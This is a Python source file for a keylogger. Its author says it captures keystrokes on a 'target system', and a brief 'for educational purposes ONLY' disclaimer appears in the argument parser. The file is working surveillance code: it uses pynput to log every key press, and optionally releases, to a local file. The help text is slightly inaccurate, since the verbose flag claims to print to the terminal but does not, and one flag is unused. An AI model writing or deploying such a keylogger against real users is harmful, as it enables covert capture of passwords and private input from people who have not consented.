"""
Author: @mydoghaslice
Date: December 2026
Description: As the name suggests this is a program that when running will capture the keystrokes of the target system on hopefully any application
"""

from pynput import keyboard
import argparse

def parsing():
    parser = argparse.ArgumentParser(prog="Python Keylogger", description="This is a program that logs keystrokes, the creater @mydoghaslice (GitHub) is not responsible for any misuse of the product. For educational purposes ONLY.", epilog="Usage example: ")

    parser.add_argument("-r", "--release", help="This flag enables 'verbose mode' where every key pressed AND released is printed to the terminal ",action="store_true")
    parser.add_argument("-w", "--writing", help="This flag is to enable writing mode which writes to the output file in a unique way to make writing more comprehensible",action="store_true")
    parser.add_argument("-o", "--output", help="Specify output file")

    return parser.parse_args()

def write(key, output):
    with open(output, "a", encoding="utf-8") as file:
        file.write(f"{str(key)}\n")

def listener_flags(args):

    output = args.output

    def on_press(key, *rest):
        write(key, output)

    def on_release(key, *rest):
        write(key, output)

    if args.release:
        listener = keyboard.Listener(on_press=on_press, on_release=on_release)
    else:
        listener = keyboard.Listener(on_press=on_press)


    return listener

def main():
    args = parsing()

    if args.output is not None:
        listener = listener_flags(args)
    else:
        args.output = "test.txt"
        listener = listener_flags(args)

    listener.start()
    listener.join()

main()
